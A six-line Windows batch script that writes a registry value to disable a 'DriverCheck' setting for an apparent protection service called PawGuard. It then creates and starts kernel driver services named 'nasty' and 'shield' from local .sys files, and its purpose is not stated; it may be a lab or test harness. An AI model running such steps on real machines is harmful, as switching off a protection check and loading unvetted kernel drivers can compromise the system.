reg add HKLM\SYSTEM\CurrentControlSet\Services\PawGuard\Parameters /v DriverCheck /t REG_DWORD /d 0 /f
sc create nasty binPath= %~dp0nasty.sys type= kernel start= demand
sc create shield binPath= %~dp0shield.sys type= kernel start= demand
net start nasty
net start shield
net start nasty
